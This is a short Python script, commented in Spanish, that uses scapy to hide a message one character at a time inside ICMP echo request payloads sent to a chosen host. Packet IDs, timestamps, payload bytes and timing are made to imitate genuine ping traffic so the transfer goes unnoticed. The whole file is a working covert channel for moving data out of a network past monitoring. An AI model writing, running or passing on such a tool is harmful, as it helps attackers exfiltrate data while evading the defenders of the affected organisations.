import sys
import time
from scapy.all import *

def send_stealth(mensaje, destino="8.8.8.8"):
    # Parámetros base de un ping real (Windows/Linux por defecto)
    # Payload estándar de ping: 0x10 a 0x37 (48 bytes)
    payload_base = bytes(range(0x10, 0x38))  # bytes 0x10 a 0x37

    # ID y seq iniciales coherentes con un ping real
    icmp_id = os.getpid() & 0xFFFF
    seq = 1

    chars = list(mensaje)

    for i, char in enumerate(chars):
        # Construir los 8 primeros bytes del payload ICMP (timestamp + padding estándar)
        timestamp = struct.pack("d", time.time())  # 8 bytes de timestamp

        # Data completa: timestamp (8 bytes) + payload_base (40 bytes) = 48 bytes
        # Ocultamos el carácter en el primer byte del rango 0x10-0x37
        data_hidden = bytearray(payload_base)
        data_hidden[0] = ord(char)  # inyectamos el carácter en offset 0x10

        full_payload = timestamp + bytes(data_hidden)

        pkt = IP(dst=destino) / ICMP(type=8, code=0, id=icmp_id, seq=seq) / Raw(load=full_payload)
        send(pkt, verbose=0)
        print(f"Sent 1 packets.")
        seq += 1
        time.sleep(1)  # intervalo similar a ping real

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Uso: sudo python3 pingv4.py \"mensaje cifrado\" [destino]")
        sys.exit(1)

    mensaje = sys.argv[1]
    destino = sys.argv[2] if len(sys.argv) > 2 else "8.8.8.8"
    send_stealth(mensaje, destino)
